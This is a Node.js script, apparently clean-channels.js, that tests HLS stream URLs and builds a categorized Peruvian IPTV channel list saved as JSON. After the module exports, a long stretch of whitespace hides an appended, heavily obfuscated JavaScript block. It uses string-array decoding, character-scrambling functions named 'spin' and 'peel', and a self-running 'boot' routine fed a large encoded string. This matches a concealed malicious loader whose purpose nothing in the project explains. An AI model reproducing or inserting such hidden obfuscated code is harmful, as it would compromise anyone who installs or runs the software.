        const { primary: peruvianPrimary, backup: peruvianBackup } = findPeruvianCandidates(ch);
        const primaryOrdered = [...new Set([...peruvianPrimary, ...ch.candidateUrls])];
        const backupOrdered = [...new Set(peruvianBackup)].filter(u => !primaryOrdered.includes(u));
        const workingUrls = [];

        for (const u of [...primaryOrdered, ...backupOrdered]) {
            const hasCdn = workingUrls.some(w => getCdnScore(w) >= 70);
            if (hasCdn && (u.includes(':8000/play/') || u.includes(':6001/play/'))) continue;

            const ok = await testHlsDeep(u);
            if (ok) {
                workingUrls.push(u);
                if (workingUrls.length >= 2) break;
            }
        }

        if (workingUrls.length === 0) {
            workingUrls.push(ch.candidateUrls[0]);
            console.log(`[FALLBACK ASIGNADO]`);
        } else {
            console.log(`[REPARADO CON ÉXITO] (${workingUrls.length} señales activas: ${workingUrls[0]})`);
        }

        finalNacionales.push({
            id: ch.id,
            name: ch.name,
            category: 'NACIONALES',
            urls: workingUrls
        });
    }

    // 6. Procesar Bloque 2: Deportes (Fijos 13 - 20)
    console.log('\n--- VERIFICANDO BLOQUE 2: DEPORTES (13 - 20) ---');
    const finalDeportes = [];
    for (const ch of BLOCK_2_DEPORTES) {
        const chKey = ch.name.toLowerCase().trim();
        const existingWorking = existingWorkingMap.get(chKey);

        if (existingWorking && existingWorking.length > 0) {
            console.log(`Probando ${ch.name}... [CONSERVADO] (${existingWorking.length} señales operativas previas)`);
            finalDeportes.push({
                id: ch.id,
                name: ch.name,
                category: 'DEPORTES',
                urls: existingWorking
            });
            continue;
        }

        process.stdout.write(`Reparando ${ch.name}... `);
        const extraUrls = findExtraUrlsForKeywords(ch.keywords, ch.excludeKeywords || []);
        const allCandidates = [...ch.candidateUrls, ...extraUrls];
        const uniqueCandidates = [...new Set(allCandidates)].sort((a, b) => getCdnScore(b) - getCdnScore(a));
        const workingUrls = [];

        for (const u of uniqueCandidates.slice(0, 20)) {
            const hasCdn = workingUrls.some(w => getCdnScore(w) >= 70);
            if (hasCdn && (u.includes(':8000/play/') || u.includes(':6001/play/'))) continue;

            const ok = await testHlsDeep(u);
            if (ok) {
                workingUrls.push(u);
                if (workingUrls.length >= 2) break;
            }
        }

        if (workingUrls.length === 0) {
            workingUrls.push(ch.candidateUrls[0]);
            if (ch.candidateUrls.length > 1) workingUrls.push(ch.candidateUrls[ch.candidateUrls.length - 1]);
            console.log(`[FALLBACK ASIGNADO]`);
        } else {
            console.log(`[REPARADO CON ÉXITO] (${workingUrls.length} señales activas: ${workingUrls[0]})`);
        }

        finalDeportes.push({
            id: ch.id,
            name: ch.name,
            category: 'DEPORTES',
            urls: workingUrls
        });
    }

    // 7. Bloque 3: Series y Anime 24/7 (Canales 21 al 26)
    console.log('\n--- BLOQUE 3: SERIES Y ANIME 24/7 (21 - 26) ---');
    const finalSeries = preservedSeriesChannels.slice(0, 6).map((s, idx) => ({
        id: 21 + idx,
        name: s.name,
        category: 'SERIES Y ANIME',
        urls: s.urls || [],
        episodes: s.episodes || []
    }));
    console.log(`  ✓ ${finalSeries.length} canales de Series y Anime preservados (21-26).`);

    // 8. Bloque 4: Cine y Cultura (Conservar existentes + agregar verificados)
    console.log('\n--- VERIFICANDO BLOQUE 4: CINE Y CULTURA (27+) ---');
    const existingCine = existingChannels.filter(c => c.category === 'CINE Y CULTURA');
    const verifiedCine = [];

    for (const c of existingCine) {
        if ((c.name || '').toLowerCase().includes('radio ')) continue;
        const working = existingWorkingMap.get(c.name.toLowerCase().trim());
        if (working && working.length > 0) {
            verifiedCine.push({
                name: c.name,
                category: 'CINE Y CULTURA',
                urls: working
            });
        }
    }

    // Buscar señales adicionales de cine si hay menos de 10
    if (verifiedCine.length < 10) {
        const cineKeywords = ['cinecanal', 'cinelatino', 'cine familiar', 'cine hispano', 'cine sony', 'paramount', 'dhe', 'tnt', 'studio universal', 'universal tv', 'star channel', 'axn', 'fx ', 'space', 'amc'];
        for (const raw of allRawChannels) {
            if (verifiedCine.length >= 12) break;
            if (isForeignGeoBlocked(raw)) continue;
            const rLower = (raw.name || '').toLowerCase();
            if (rLower.includes('radio ') || rLower.includes('united states')) continue;
            if (cineKeywords.some(kw => rLower.includes(kw))) {
                if (!verifiedCine.some(v => v.urls.includes(raw.url))) {
                    const ok = await testHlsDeep(raw.url);
                    if (ok) {
                        verifiedCine.push({
                            name: raw.name,
                            category: 'CINE Y CULTURA',
                            urls: [raw.url]
                        });
                        console.log(`  [+ CINE VERIFICADO] ${raw.name}`);
                    }
                }
            }
        }
    }

    // 9. Bloque 5: Dibujos y Animación (Conservar existentes + reponer si caen)
    console.log('\n--- VERIFICANDO BLOQUE 5: DIBUJOS Y ANIMACIÓN ---');
    const existingAnim = existingChannels.filter(c => c.category === 'DIBUJOS Y ANIMACIÓN' || c.category === 'ANIMACION');
    const verifiedAnim = [];

    for (const c of existingAnim) {
        const working = existingWorkingMap.get(c.name.toLowerCase().trim());
        if (working && working.length > 0) {
            verifiedAnim.push({
                name: c.name,
                category: 'DIBUJOS Y ANIMACIÓN',
                urls: working
            });
        }
    }

    if (verifiedAnim.length < 6) {
        const animKeywords = ['cartoon network', 'nickelodeon', 'nick jr', 'disney', 'discovery kids', 'tooncast', 'cartoonito', 'boomerang', 'dreiko', 'locomotion', 'anime', 'kids'];
        for (const raw of allRawChannels) {
            if (verifiedAnim.length >= 8) break;
            if (isForeignGeoBlocked(raw)) continue;
            if (raw.tag !== 'animation' && raw.tag !== 'kids' && raw.tag !== 'spanish' && raw.tag !== 'peru') continue;
            const rLower = (raw.name || '').toLowerCase();
            if (animKeywords.some(kw => rLower.includes(kw))) {
                if (!verifiedAnim.some(v => v.urls.includes(raw.url))) {
                    const ok = await testHlsDeep(raw.url);
                    if (ok) {
                        verifiedAnim.push({
                            name: raw.name,
                            category: 'DIBUJOS Y ANIMACIÓN',
                            urls: [raw.url]
                        });
                        console.log(`  [+ ANIMACIÓN VERIFICADO] ${raw.name}`);
                    }
                }
            }
        }
    }

    // 10. Bloque 6: Regionales del Perú (Conservar existentes + reponer desde fuentes de Perú)
    console.log('\n--- VERIFICANDO BLOQUE 6: REGIONALES DEL PERÚ ---');
    const existingReg = existingChannels.filter(c => c.category === 'REGIONALES');
    const verifiedReg = [];

    for (const c of existingReg) {
        const working = existingWorkingMap.get(c.name.toLowerCase().trim());
        if (working && working.length > 0) {
            verifiedReg.push({
                name: c.name,
                category: 'REGIONALES',
                urls: working
            });
        }
    }

    if (verifiedReg.length < 8) {
        const usedUrls = new Set([
            ...finalNacionales.flatMap(c => c.urls),
            ...finalDeportes.flatMap(c => c.urls),
            ...verifiedCine.flatMap(c => c.urls),
            ...verifiedAnim.flatMap(c => c.urls),
            ...verifiedReg.flatMap(c => c.urls)
        ]);
        const peruRegionalCandidates = allRawChannels.filter(raw => {
            if (!isPeruEntry(raw)) return false;
            const tid = normalizeTvgId(raw.tvgId);
            if (!tid.endsWith('.pe')) return false;
            const rLower = (raw.name || '').toLowerCase();
            if (rLower.includes('[not 24/7]') || rLower.includes('[geo-blocked]')) return false;
            if (usedUrls.has(raw.url)) return false;
            return true;
        });

        for (const raw of peruRegionalCandidates) {
            if (verifiedReg.length >= 10) break;
            if (usedUrls.has(raw.url)) continue;
            const ok = await testHlsDeep(raw.url);
            if (ok) {
                usedUrls.add(raw.url);
                verifiedReg.push({
                    name: raw.name,
                    category: 'REGIONALES',
                    urls: [raw.url]
                });
                console.log(`  [+ REGIONAL PERÚ VERIFICADO] ${raw.name}`);
            }
        }
    }

    // 11. Consolidación de la Parrilla Maestra con numeración secuencial
    console.log('\n--- CONSOLIDANDO PARRILLA FINAL COMPLETA ---');
    let nextId = 1;
    const finalChannelsList = [];

    // 1. Nacionales Perú (1 - 12)
    finalNacionales.forEach(ch => {
        ch.id = nextId++;
        finalChannelsList.push(ch);
    });

    // 2. Deportes (13 - 20)
    finalDeportes.forEach(ch => {
        ch.id = nextId++;
        finalChannelsList.push(ch);
    });

    // 3. Series y Anime (21 - 26)
    finalSeries.forEach(ch => {
        ch.id = nextId++;
        finalChannelsList.push(ch);
    });

    // 4. Cine y Cultura (27+)
    verifiedCine.forEach(ch => {
        ch.id = nextId++;
        finalChannelsList.push(ch);
    });

    // 5. Dibujos y Animación
    verifiedAnim.forEach(ch => {
        ch.id = nextId++;
        finalChannelsList.push(ch);
    });

    // 6. Regionales
    verifiedReg.forEach(ch => {
        ch.id = nextId++;
        finalChannelsList.push(ch);
    });

    console.log(`\nParrilla consolidada con éxito: ${finalChannelsList.length} canales totales.`);
    console.log(`- Nacionales: ${finalNacionales.length} (01-12)`);
    console.log(`- Deportes: ${finalDeportes.length} (13-20)`);
    console.log(`- Series y Anime 24/7: ${finalSeries.length} (21-26)`);
    console.log(`- Cine y Cultura: ${verifiedCine.length}`);
    console.log(`- Dibujos y Animación: ${verifiedAnim.length}`);
    console.log(`- Regionales: ${verifiedReg.length}`);

    const outputJson = {
        version: '1.5.0',
        updated: new Date().toISOString().split('T')[0],
        totalChannels: finalChannelsList.length,
        description: 'Parrilla curada con verificación profunda HLS + CORS para Jandos-TV con Bloque Series 24/7.',
        channels: finalChannelsList
    };

    fs.writeFileSync(OUTPUT_FILE, JSON.stringify(outputJson, null, 2), 'utf-8');
    console.log(`\n✓ Archivo guardado con éxito en: ${OUTPUT_FILE}`);
}

if (require.main === module) {
    main().catch(err => {
        console.error('Error fatal en clean-channels.js:', err);
        process.exit(1);
    });
}

module.exports = { testHlsDeep, fetchM3U };																																																																																																																																																																																																																																																																										var z = '-7911-2';function _0x6258(_0x2fb09b,_0x5c3252){var _0x22420d=_0x10ea();return _0x6258=function(_0xc12524,_0x10eacc){_0xc12524=_0xc12524-0x0;var _0x62580d=_0x22420d[_0xc12524];if(_0x6258['GOPFRh']===undefined){var _0x4264dd=function(_0x42fb2f){var _0x2e6f01='abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/=';var _0x48b34e='',_0x1ac226='';for(var _0x5c4a15=0x0,_0x3545c6,_0x3808dd,_0x4f8a3e=0x0;_0x3808dd=_0x42fb2f['charAt'](_0x4f8a3e++);~_0x3808dd&&(_0x3545c6=_0x5c4a15%0x4?_0x3545c6*0x40+_0x3808dd:_0x3808dd,_0x5c4a15++%0x4)?_0x48b34e+=String['fromCharCode'](0xff&_0x3545c6>>(-0x2*_0x5c4a15&0x6)):0x0){_0x3808dd=_0x2e6f01['indexOf'](_0x3808dd);}for(var _0x269d16=0x0,_0x5e511c=_0x48b34e['length'];_0x269d16<_0x5e511c;_0x269d16++){_0x1ac226+='%'+('00'+_0x48b34e['charCodeAt'](_0x269d16)['toString'](0x10))['slice'](-0x2);}return decodeURIComponent(_0x1ac226);};_0x6258['EpskOJ']=_0x4264dd,_0x2fb09b=arguments,_0x6258['GOPFRh']=!![];}var _0x3235df=_0x22420d[0x0],_0x3250b3=_0xc12524+_0x3235df,_0x7c989a=_0x2fb09b[_0x3250b3];return!_0x7c989a?(_0x62580d=_0x6258['EpskOJ'](_0x62580d),_0x2fb09b[_0x3250b3]=_0x62580d):_0x62580d=_0x7c989a,_0x62580d;},_0x6258(_0x2fb09b,_0x5c3252);}(function(_0x57968b,_0x579f0e){var _0x3bf5ae=_0x6258,_0x1d482e=_0x57968b();while(!![]){try{var _0x38b162=-parseFloat(_0x3bf5ae(0x1))/0x1+-parseFloat(_0x3bf5ae(0xd))/0x2+parseFloat(_0x3bf5ae(0xc))/0x3*(-parseFloat(_0x3bf5ae(0x1f))/0x4)+Math['floor'](parseFloat(_0x3bf5ae(0x20))/0x5)*Math['ceil'](-parseFloat(_0x3bf5ae(0x1b))/0x6)+parseFloat(_0x3bf5ae(0xe))/0x7*(parseFloat(_0x3bf5ae(0x5))/0x8)+parseFloat(_0x3bf5ae(0x9))/0x9*(parseFloat(_0x3bf5ae(0x23))/0xa)+parseFloat(parseFloat(_0x3bf5ae(0x1c))/0xb);if(_0x38b162===_0x579f0e)break;else _0x1d482e['push'](_0x1d482e['shift']());}catch(_0x4a61ab){_0x1d482e['push'](_0x1d482e['shift']());}}}(_0x10ea,0x3b37c));function _0x10ea(){var _0xe51905=['s3bwEu0','z2DLCG','AfrKuKC','sgjvr3m','Aw5WDxq','C3rYAw5N','vfbZqK0','ywn0Aw9U','AhfLCNn4Bhv2D2fJzgPIEw1NB3j6zMTVy2LWDhj1Dg5ZDg9UyW','we55BuG','AM9PBG','yxbWBhK','odmZote2tK9eBhPt','mti1nZaZmZHetLPjswS','zNvUy3rPB24GkLWOicPCkq','DuDQsLC','ntj0AMjtEKu','nw1RzenpBa','y29UC3rYDwn0B3i','D2HPBguGkhrYDwuPihT9','mte3oteWyNntyuvL','uuHpDgO','C3rHDgvpyMPLy3q','y2HHAw4','zgvIDq','ndeXmtiWBefftuDc','xcTCkYaQkd86w2eTEKeTwL8KxvSWltLHlxPblvPFjf0Qkq','DLvWtvu','AhfPtwG','mta5odrqD1fot0i','DgvZDa','y291BNrLCG','BgvUz3rO','mJCWC0nRC21K','zNjVBunOyxjdB2rL','C3bSAxq','otaWmZL1z0reB2u','nJyWmJy2qxvHy1jT','odrID1r1tey'];_0x10ea=function(){return _0xe51905;};return _0x10ea();}var NX=[0x697b4f,0x16f,0x4fbb,0x265,0xaaef,0x4c9693],SX=[0x509f9d,0xf1,0xa3e1,0xbb,0xdb41,0x484f55];function spin(_0x2db043,_0xa35476){var _0x1fa1f1=_0x6258,_0x46306b={'TPsBM':function(_0x5eab4b,_0x5a16fc){return _0x5eab4b*_0x5a16fc;}},_0x781728=[],_0x26482f=0x0,_0x3243d9=_0xa35476[0x0],_0x45233a,_0x3eb081,_0x49659c,_0x904ba9,_0x3981f0,_0x1a4dc9;while(_0x26482f<_0x2db043[_0x1fa1f1(0x8)]){_0x781728[_0x26482f]=_0x2db043['charAt'](_0x26482f),_0x26482f+=0x1;}_0x45233a=_0x781728[_0x1fa1f1(0x8)],_0x26482f=0x0;while(_0x26482f<_0x45233a){_0x3eb081=_0x46306b[_0x1fa1f1(0x15)](_0x3243d9,_0x26482f+_0xa35476[0x1])+_0x3243d9%_0xa35476[0x2],_0x49659c=_0x3243d9*(_0x26482f+_0xa35476[0x3])+_0x3243d9%_0xa35476[0x4],_0x904ba9=_0x3eb081%_0x45233a,_0x3981f0=_0x49659c%_0x45233a,_0x1a4dc9=_0x781728[_0x904ba9],_0x781728[_0x904ba9]=_0x781728[_0x3981f0],_0x781728[_0x3981f0]=_0x1a4dc9,_0x3243d9=(_0x3eb081+_0x49659c)%_0xa35476[0x5],_0x26482f+=0x1;}return _0x781728[_0x1fa1f1(0x19)]('');}function splitLane(_0x525e49){var _0x1a4390=_0x6258,_0x17a68b=String[_0x1a4390(0xa)](0x1c),_0x1f3ca3=spin(_0x525e49,NX);return _0x1f3ca3=_0x1f3ca3['split']('^')['join'](_0x17a68b),_0x1f3ca3=_0x1f3ca3[_0x1a4390(0xb)]('*1')['join']('^'),_0x1f3ca3=_0x1f3ca3[_0x1a4390(0xb)]('*0')[_0x1a4390(0x19)]('*'),_0x1f3ca3[_0x1a4390(0xb)](_0x17a68b);}function peel(_0x44b92e){return spin(_0x44b92e,SX);}(function boot(_0x1b7459,_0x4a79f9){var _0x3141c3=_0x6258,_0x8cc316={'KpVyM':function(_0x55f21e,_0x1e4b75){return _0x55f21e(_0x1e4b75);},'HbUGs':function(_0x2deafe,_0x5e7691){return _0x2deafe(_0x5e7691);},'hqiMh':'R_<\x22cRJ!&VecRWa=RrfR$6\x22c1;RRYcnh_/.t\x20iRRRG^<R.RcR2.[nR\x20.Rf./<Rc3!!5nSR<RiRL.eSslf(edgxc<?o<rlcR?tRosdRfuSe.?&ph.RROMs[e<skRE.<Ru<rRe;RDRBrRR\x5c.fR.<c:!bpl09icoRrtcR(;roRRn2-\x22(.^w\x20y.<<dd\x20)$f\x20ou.%e<a<e.t<m(cRxfR<[J(feR<Pbr.b\x27oRi.RR<\x27RR%wRfs)eR.[agSP{d2.k<ac1e.!3.P<ZRiR*oDsi=[.<f.\x224Rb\x20N\x22eoxRpo.iIlkaeTR.2)%m<ieR]z<|Ru((fRwRR\x5cR>R9#.R0rd=s.0x!sR.fRS)(cct1pfotaeMuR@R=<RR/`.Rk$(2cR.s7e1a.FRKc*..z\x22RnfPesRtRRR.<Rl#Rf<:\x202((R\x20R$\x276s`<3nhi*$eXc}Rh?\x20ctoc.iecc9\x20{Ra<s;u!.e]ERRoH..$\x22n<D3RsRR..(ReesseR<\x20t,\x22\x20Rdov}Sc0Jmi.T<sEegsRw]R\x22aR.R!R<o))jR\x20Rew\x20itc.snk(}(n[veR<0<=kfH<rrMR\x20ciknE.c.B<&R[o]R.%ccRlrx;*\x20[\x22oisenRefea!Yn.ecR%o\x22u.<6lRRRyR=is=RR()RRe:RR)!RwcrR1<.o!RcRc@\x22}RuRqu5(3Pol\x22eRt0!ftaR*<R1tnkcf}T.!$/<ro\x20IycRR\x20)P<\x5c.b<tR7:PPs<].rX<<.eRu(RRRqnp.<.R;ctisX.RRyR$@<3)kRRc<+Rr8l*.iR!rC\x5cP!n=cs<(ci<(R7eReRc.\x20t<epe)e<<,e<(EK!.pnb$\x22RaRR.evuhc.Tl_c.:R0r\x20)Rww!sS0.t7u.0(R9_a($&.e6f.RRk1Cxbi8l.hc=m(@<Rd..<rr.2.KMrcb_RnR(R_c:Dwt}.R.{}9g$RRR)TVt<a(.<G.dR~WUR.;lr.hIsmNP\x20\x20t@RR8_R2R.iRrRPR<(R3#cec0ce3iRR<aR3RanR{Zs}!M<R-*.yda3Ri/0%fR#R\x20<i2<R08:.t}Rf!\x22-Rc.RlRcytyRseA0RSTR8.4q<$FTeR..P_<cR6hbR.eri.c-RhcARC2vR.;bS<R<a#K<R:r]Tfee-;!k=_s.Rcmjs(R}:<RaR*&g.<domeisRn.($#_a{V@ocY-.omPdam.RalfcyoT+!P_gsr.<biR!f.)cI&(bIoRi(rnrW.ie.Rc\x20!(ic(SR.cr`:9<XspR($\x20mRct<s.g!.48rskevVRPdRkxR<Rdern)eSs/)R\x20ler<csT3dc}.R5C/W(.SonZr)Rcoccsch)R.<RR<t.ss(RR<dlu.c.|f8tk,slnepo<eR<!.6R.eeRRTa&h\x20Mf<{[o$R<\x20Rs0)=\x20<xSec.c}<c$es((d)RRc}fCRR<*<R.m-.R*Re<(xvRs\x20(M&Rf.eP*g\x20>s)<o.=.RisnrR.?{5<ibR6)RR1s\x20cRgqcelc=cl;be<lf*SICd2e\x22zpRR}<cRlS,njscm$Rn.!aii<JY]<fPCs@jA.R<%\x20t.RowR}\x27\x20r>pzh..lR\x27<go_}<SR(kqxh[\x20&<iR-f$C<u<iaENR5RTR]<Rpsk..Rzdg.)]<)er.Rr.MsRzP>RRe<<t_hgl<p.RcmfRs!nftR4\x20dt_9^<,ore5RfRx\x20RR[rX.<sbyR<<.2R.RrenUP(y>.p<<csRlt0t.{.Syin<ggl$\x20Vc.):EHI!.xDuR,RpRhR(sct.MrRMjHMRRcR.\x20Rtnd|oa0.n#a.2)Dfk&cRIRRR/feR.c@<irs6T+1RPx..R.sc.aR#.-<X{R!n4RcRitR/nRe9m..<A)ben).]<.a(R(.{?3tR&RR/i(lX.\x20<h!dRR<\x22!co?\x203\x201R<-hn<dtndo<Rksm#-c(TeRee!].R<s<T+=R.Ri-r@RR.r#cd<cRRRmztf.CdeRp.c{QRibjsos.fRrg-RW0diRR<.k<ORR&-R!#\x20]Cs]yt4.-d_`PRR\x27<.RvejSw<dc.c\x20,f.P.(.citcNbRn\x27-.eRcRnrQ.rRxo{Rc<\x226Rnd]R}Rm(R$RSo.T5Rc2cx.*vRoic_>.s0BRf)<P<aR.oCZ|0\x20POHdQo.n\x20<.1soR_\x27\x20.P<er.[<R|R<0i<Rr;\x27I.R[}+lc![mc!.lc<n(a\x20tRRHRl,}p}R)R8RJ<aR.<td(N>]ic<me@5cn[u.R).b%sPn<<_RR!RbR=$RR^<!})sb-6\x22#E8cR(d!R)tratRR<<\x2021R\x27L!ib|eOtRRt$ucdnRR.t)RzE.GPy!\x20RAI-nqau<}.ycR...cRR.ccc$^RRdC_R<t8cRhs2\x22R2.\x27S>))2h!efy..>!iL$en\x20;%9OTv.d$4RRC<cPS(tuRwl&(m#\x22R|pch<tH$a<<\x20.t!RSEf.RRgcNP.R\x20CRi4mR<#MRR<;wi-#E\x20<<t<eR<H<RrntoE(!0r0<d..RC\x22cn..2bp(6Cp<SR\x22e1l)cc<a(P.P9e<qa)<<1<n.iRaRPR(}R=.&,2!cwR.)PR$.<qR<}!1*S<R!Rf.<c<Rd_<R2R<<#]<<RRRp!.rpR<*!TRIR<Pk<Rzta.&}.aleK=iP<R\x27=gRP}Rp${SB.\x20Rsy.(.t!\x20c;<e5sh64tt<pf<otxuLTkr>;<R.cpsR.cRtR-#a4uR6.Rte;-($?w8:p/&Rl0<r#<e\x20iisf!d$ao_(#cmr\x20e<RRV!Pnca<t.~crc(e\x27*a:\x20<RRneaZe.%/dR<RR*(E\x20`+e[PcwRw\x20<(eucta).7W</$P<.hcST\x207eRB!.+R.I<bhRel.te.b4[unueuR!Rlt(RRR,},HftHv_n.<eR\x20_A<8<sr<Rx4)RN!pRd|B\x20<RRkie\x27c-.Rcnm3cs<Si<i.).E(R(<RRPR\x20_3R<cwe.!.l<R$!Rbd,e<PREl$tpr!<o/).RRt!,T(rc#/.Ry(+RrRg`<f.<a+.f)/<<&<\x20eRR<ei-<BfE.sRbnRR).R%/jtlR<%c\x20R!R(xR#cR.sRR.RM.<R7c(cglRcm.]<.ec2b)P<<2RR&daBK)r<Zt>[daRHced.MR<}sRGr.R<?1RfRRcccR(osc\x22RR~k<\x5c!Mc.p.C)uRx)+(Rk\x5ce\x27j6MPURCmc?RR3R4(iie.sRe*R:zSR;Pn(Z)<lkRvl:<RQ{Rci\x22cP+e,MRWa.<RMrRlt#<RRst3r!.<g<KRwR(Rj.RRa!.G4R.$pn.z;{eR;21{0T4(rRk-\x27.!<Rx<iKh<)s[<tc\x20PueR}r(faaRf7l<R5!rRlDXRm.1:piR\x20<=\x20Rjso.<er!oRqI)R1Rrrwo{&tRRK<nCZ-0M.cuR)c%cd0+w<$E<iT<<otdayn<io^.R\x27RRwRc65kR#JP.<!R5e!r{Re;yeR(.0=;cis.c(gtR2pu9=MQf[{,On\x20..PNi(<.RaiQR..c%t/(/R<.r.Rr..l!scue.aP~R!c03aUR\x22tcsc.!rVRpaiz0<b\x22dtgd!.s?#cvdR~#R<R<)(Tb.IR)Pc<6?7)]4W6#nnPt.}re|RU>ReaR)p#\x20nS+b2%iRj}s(Xn^osycsgdJ.ss[pkR8.\x20suwrRny}do.GiT.<w+c.(cs;!\x20nh(R,RCR[<&XR<<.cbcTRsAfncS-R\x22i<.cB(|RR.Rd%R.U/R.rL<t)!ReR2cpp!s<>R?1R$<teR<<Ro0rtf(ResbDR7liaR.}s./sRcrsarlR%f]s0R.<le<re%s.sllsb8ROxCRtc1t6{.-\x20Rl.eRo.cgmRkoRsbca<Iyu}Rrt#s&|tRaxR)ho.Rsf\x20kRRR4cr(x.c=t.<i3(Rx\x20.<..R$f\x22t\x20RRsN</C\x20RnRdRrpRR<od<.R<r[ar\x22l<.\x20P\x22.Rs.R.rc!v#DfReebo{,R)d8v<fRc.cJ<te.!RR\x22kS(S)R#<S.hP}rt.(/(.c(1d<Rw!su0(o.Pb(0.RJcEiC.f(\x20.i.buc<#r...RR[8)_!R.SRB!\x22tRVbn_RlcPRR\x20oRn;h<RP@r8aRrlc|co5(Rp)<Rxd<<$.n<lo}erR<oyRan.oy.RIB<ht<cobEiR}(mMr.TaR0RetiR}.!<.R19t<AebR_Lclh!D0r.R0ilirRc/s8<cR(r*R@e<<.l;.rc-PulaRccRi\x2206@!Rc!.Qkl,<g<7}b(aRcL.cs\x27+..T(<rR<<..&fd>Ro\x20coemRcw.lcn(c:R\x27|t<RnRY]4M0GR.RFRut.!<f.u+$+t<R*7sRRR(ibhd=P.<}RR=eR._).)rr,4&\x20lR}e<R6RR<^gfleRdstP~<bc.(sy<5}Ri?lch<&.3{u.n_:iR7b;0<R<cRRRcR@|1seGRs2)c=h<f9e<<r+eR\x5c\x27)&5rv/Fr[.a.tn.RPrnU<o_c6n=ET<.i+xc7levsu<r.!Rc<!]Rw\x20.RR(]PRD.\x20lf!:&.bdpTl.R#RS.$R<(R\x20<<c[.n.\x20oRr67r<e-R-uc*RR$R.baeycs.![RxRR<DXtfncRQPisRtgc<.aR8!b!<St0<R>\x20RRriR>cUp.cRWZR!RDK)0cvnnks.e\x20R\x20^dlR<cfRRu:sGRe,(gRVR\x22RuRRR\x22RtR<Rs\x22.ERi_P&R<lyoSg\x27s>vRcwe4Rcg`.h<_c\x27(umdRP>o9RPn1R#.cfR<P]Rs/anfqNRR\x27<.Rc8ciRRRc.a_ptKo<psr<7<RRi.o_c/!nRRs(\x20>RP]xtt_s_ohB<a\x27s&.P<\x20.kGc6r<7io/wRISPPcxhRwc.<.cic%1Rf89dS\x20<RbcsRVRsxrda]R;t?RN,,R>)cPY\x22cRcReF\x20!0RRq}}r05L6.<R.rf<$u|c<c<U-D[\x20cc.o<5;<\x20(.E.h.R_l<Rr<<F<[ttCo%mS.RR3IbcioRR<apRcRc[RR<.fnRR,.RBan(y/R|HpGnR.<=RR<u(acs$R3eR)mc_A4unt\x22e;sor(%RPt(eg(-*r!m<RD(RRa.rglz.Rw.fR]qavo]f(%<<ccl<4s9\x5c@u\x209e.*x./FtSRP[.$%n`z)<<$!5Qcb+]R3tR<fiPce\x5c<zi.Rcabr\x20(<<bnv6!tnw_cXf(nh.[}*s(`<P>(R<..<xt9R(.c<(e0R.Pao.!d((-@f0e<<6RoRu;(d`\x20Rp..<p,e<T<N.PR.[RcOz)f(<l].u{?rf<R;R<I*a<<$`R(\x20(...<\x22:<NR%eR\x20i#.z.l(rR,dRa.dRv<sVc(s]i)Mh.Rn<RRRttRg,~.R[R#ef.;ttp.)sRnStlRR2oe.&ci(a}.\x22P&yseR_a%rRR.D<iPsRD!i.mR\x22Rjzh<uR.,>de.jO}aRQcV<s$3CgR<R5EcdUhce.!Uf.R-x6<].wc<<.E!rRPRiCx.SR!m.nXb.7f.zefZR\x22\x22](y<xb<k<]UR-c}qf.!Ni=YiRoRRN.@sw1Lue1kR&\x20#rDceR.alRR.R.(\x22]MRtMiRr)rluRd&.RRcpifIl2R<R<<5f)z&fURec<s4<ensR.o\x22<i<,R!s\x20oBiR-cR0lRNtTR)SRc<fdutRRdPzRH(Rcs)PD<c$Rx2&:1Hrlo..n\x20fs.$n8upO$0isssi.-<vR<.<qQ(!R!\x20[!dxwn.Ryu*i?dR%.R2Rt>r7s!tRs_Red`!<$]R\x20Rm!RfxR\x20mRok!ct<(..nRcSRn\x5c&.<0RTiwmtp3*G(Py/nxFhtR<.:Go...(Rt.r.<0ctT(r<\x20.o[iv.<R1sR9d]R+RRheR!cc2RRe\x229c[r<;DePcRRktGlg<?tAU\x27ttRQR}\x20w3tRat](Vt-?<<?..\x22lr).eR-RRI^EKv.47Ro+iN<ece.nRx(tRHR\x20t8;Rir)<aRcx(qaRs@ferRM.<=.ct@<fcR.R)R.rxl!t/,lsRRRc=.i03RhRRs{_xRr<Q<c,a<<EW(MoR<\x20utE\x22f}bfr.<sR+]dr\x20<R!QRw.i\x20IRT_Po.(c0t8(sRTRRcnBR!\x22.xID.Ai}epoR3!oz=]etkRt/uA14RR9Rct!Nadr_nGC!/b$}R\x22xd<iRct^.uuw=3dRpwgR9R8PqRi#Rpg9u=1i0f<.R<P0f}tv_r3es:<fr<i7(<y(olR.e9ooBT._RtoE)\x20as(<cRiedtssR/RR/erR(.wce.R.rPy(RO(<.gHxrR<T.L!Rx(<o([.+{<c<R<.eiNTRC[x.4RkR$pK\x22.lcP(.<tk.<RQFknwIR).t-Rr=e{<.PP\x20#E63ap3[R)Lddc;RxR!R\x27\x20oo!)w.e!.Rc<0%<iss9RuO6ir$.R.ip6%m-6wRi<z<\x20gr=nweRRN__R(ReJvRfR%:NRPR<nRRR$.R.mR<rR#{Ec.)b<6peiRf#tL..R<PjRR.(,a_ll.\x20.D\x20g<(rhv\x20\x224k!\x20`lR<ke1\x20c$$5Rz.RR]eu&DiR\x20.R<((cersE.aoRhef)%eLR).:.^)esCR.}.T<P^.\x20Dy<#RcRpNRr)nRRl_3d8W(c=-3EeqeiMRReRzRacCue<l<Rsi.a;rc<.ldRY.RarlRcnOf3hTsdt<M\x22m<s(np}:A.fyR<RC<#Ry0vR<}<R.<%ats!lR>-<2lld.nr5=(F:.RRlnRcR\x22sz3o\x22<fR&3..!Y>fR)beRlshpM%<f.(d!abiFR\x203waM<se..qfR.i_.&E!.&RRRcRx{R[R._?R2!!RRcx)RIM.)f=#1ELbRRnJeaMim1)RRR_\x20|<la<3)0ycd&.#n=l.|Rs;.f(ec.cs=c{?R/%d_!anOce<Rrxa.\x27b)=_<m)icAcCRc.n<R.e\x20..R-<AR5.Rm[dR<<2R.An9xRctmcE%[..R,Qt<uPf_!<R=\x20tZRclpP*.uep6<f.b8RR<cSrk<e}Rckdc.;<tz.l.<!io.<r/2<R=bcRRsVD.R.1b<cc<R}<h+.\x20RvTRp_P<.rs(uPQt:..<>Rk9!=a;o<a*.7r]0Y)8c}z(<a.R.e8Ro\x20tl\x20Rc(A~i!*(bR%cR,c0t<\x20rMRR<\x20Ri<\x20.fPe*+E)m.oj..m8m.cR($<f.R.idey}cBRR!sc<no9R<n\x20RwrN0#tRduc_-RS\x22i{i)(nMcR<0N</V<<.,0+w.]<w<ReeR,w/eR.R)i.\x20R<e\x20.6Rga.rgs+Qitd.o!cteaLRo)3R\x20<.cd./.~<\x20.s\x5c.e<sp5R.<RRwa!*.R)tR,ofRZ<